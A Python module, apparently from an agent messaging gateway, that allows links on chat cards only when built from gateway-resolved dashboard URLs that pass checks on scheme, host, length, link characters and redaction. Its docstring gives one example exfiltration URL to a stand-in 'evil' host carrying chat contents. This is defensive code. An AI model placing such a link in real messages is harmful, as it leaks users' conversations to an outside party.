"""Links on a channel card, made only by the builders here.

A model-chosen URL on a card is an exfiltration path (``https://evil/?d=<chat>``), so
a :class:`~kiro_crew.messaging.cards.spec.Text` run carries a link only as a
:class:`Link`, and a :class:`Link` comes only from a builder in this module. Each
builder takes a URL the gateway itself resolved (a page of its own dashboard), never
one an agent or a person wrote, and refuses one that is not ``http`` or ``https``
with a host, that holds a character a platform's link grammar would read, or that
the payload redactor would change.
"""

from __future__ import annotations

import urllib.parse
from dataclasses import dataclass, field

from kiro_crew.messaging.renderer import display_safe_for
from kiro_crew.messaging.transport import TransportCapabilities
from kiro_crew.platform.context import redact_via_context

_BUILDER = object()
#: A URL a card carries is at most this long (Slack's link and button URL cap).
URL_MAX = 3000
_NO_MENTIONS = TransportCapabilities(mention_grammars=False)
#: Characters that end or split a Slack ``<url|label>`` link.
_LINK_GRAMMAR = frozenset("<>| \t\r\n")


@dataclass(frozen=True)
class Link:
    """A link a builder made: *url* is shown as *label*."""

    url: str
    label: str
    _made_by: object = field(default=None, repr=False, compare=False)

    def __post_init__(self) -> None:
        if self._made_by is not _BUILDER:
            raise TypeError("a card link is made by a builder in messaging.cards.links")


def gateway_link(url: str, label: str) -> Link | None:
    """A link to *url*, a page of this gateway's own dashboard, or ``None``.

    *url* must be one the gateway built (``session_deep_link`` and the like). It is
    refused when it is not ``http``/``https`` with a host, holds a link-grammar
    character, is over :data:`URL_MAX`, or reads differently once redacted.
    """
    if not isinstance(url, str) or not isinstance(label, str) or not label.strip():
        return None
    if len(url) > URL_MAX or any(c in _LINK_GRAMMAR for c in url):
        return None
    try:
        parts = urllib.parse.urlsplit(url)
    except ValueError:
        return None
    if parts.scheme not in ("http", "https") or not parts.hostname:
        return None
    if display_safe_for(url, _NO_MENTIONS, redactor=redact_via_context) != url:
        return None
    return Link(url, label, _BUILDER)
